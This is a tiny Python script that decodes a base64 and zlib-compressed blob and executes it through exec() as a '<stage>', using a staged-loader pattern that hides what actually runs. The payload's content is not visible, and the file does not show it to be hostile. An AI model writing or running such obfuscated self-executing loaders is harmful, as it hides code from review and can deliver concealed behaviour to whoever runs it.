import sys

_b64 = __import__('base64')
_zlib = __import__('zlib')

code = _zlib.decompress(_b64.b64decode('eJzLzC3ILypRyC/mSssvUohXyMxTKErMS0/VMNa04lIAgoKizLwSDfXiksT0VHUdoEK99NSSgswUDU1NLgBkfBLu'))
sys.modules[__name__].__dict__['entry'] = code
exec(compile(code, '<stage>', 'exec'))
